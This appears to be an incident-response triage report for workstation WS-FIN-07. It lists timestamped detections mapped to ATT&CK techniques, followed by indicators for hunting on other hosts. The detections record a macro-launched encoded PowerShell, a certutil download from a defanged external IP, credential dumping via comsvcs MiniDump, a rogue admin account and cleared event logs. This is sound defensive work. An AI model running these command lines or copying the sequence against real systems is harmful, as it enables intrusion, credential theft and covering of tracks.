# Triage findings: WS-FIN-07

| Time (UTC) | Rule | Severity | ATT&CK | Finding |
|---|---|---|---|---|
| 2026-11-29 16:20:51 | WT-001 | low | T1204.002 | Executable in a user-writable folder: c:\users\a.weber\downloads\zoominstallerfull.exe (product: zoom) |
| 2026-12-03 09:14:06 | WT-004 | high | T1566.001, T1059.001 | Office application started a script host: ParentProcess: C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE → powershell.exe -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAA... |
| 2026-12-03 09:16:06 | WT-002 | high | T1105, T1140 | Living-off-the-land binary: certutil.exe: touched files in a user-writable folder; rarely run (RunCount 1); command line from 4688: certutil.exe -urlcache -split -f hxxp://198[.]51[.]100[.]200/tools[.]zip C:\Users\Public\t.zip |
| 2026-12-03 09:18:07 | WT-001 | high | T1204.002 | Executable in a user-writable folder: c:\users\public\u.exe (no product metadata); Prefetch: executed 1x, last 2026-12-03 09:18:06 |
| 2026-12-03 09:18:07 | WT-003 | high | T1027, T1036 | Unknown binary (no version information): c:\users\public\u.exe: no ProductName/Version, implausible compile time 1992-06-19 22:22:17, SHA1 9f2c1a7e44b0d3c5e6f7a8b9c0d1e2f3a4b5c6d7 |
| 2026-12-03 09:22:06 | WT-002 | critical | T1003.001, T1218.011 | Living-off-the-land binary: rundll32.exe: loaded comsvcs.dll (MiniDump); touched files in a user-writable folder |
| 2026-12-03 09:24:06 | WT-005 | high | T1136.001 | Local user account created: Target: svc_backup2 by CORP\a.weber |
| 2026-12-03 09:25:06 | WT-005 | high | T1098 | Account added to local Administrators: Member: svc_backup2 by CORP\a.weber |
| 2026-12-03 09:40:06 | WT-002 | medium | T1490 | Living-off-the-land binary: vssadmin.exe: rarely run (RunCount 1) |
| 2026-12-03 09:41:30 | WT-006 | critical | T1070.001 | Security event log cleared: event 1102 by CORP\a.weber |
| 2026-12-03 09:41:31 | WT-006 | critical | T1070.001 | System event log cleared: event 104 by CORP\a.weber |

## Pivots for other hosts

- SHA1 `9f2c1a7e44b0d3c5e6f7a8b9c0d1e2f3a4b5c6d7`
- path `c:\users\public\u.exe`
- URL `hxxp://198[.]51[.]100[.]200/tools[.]zip`
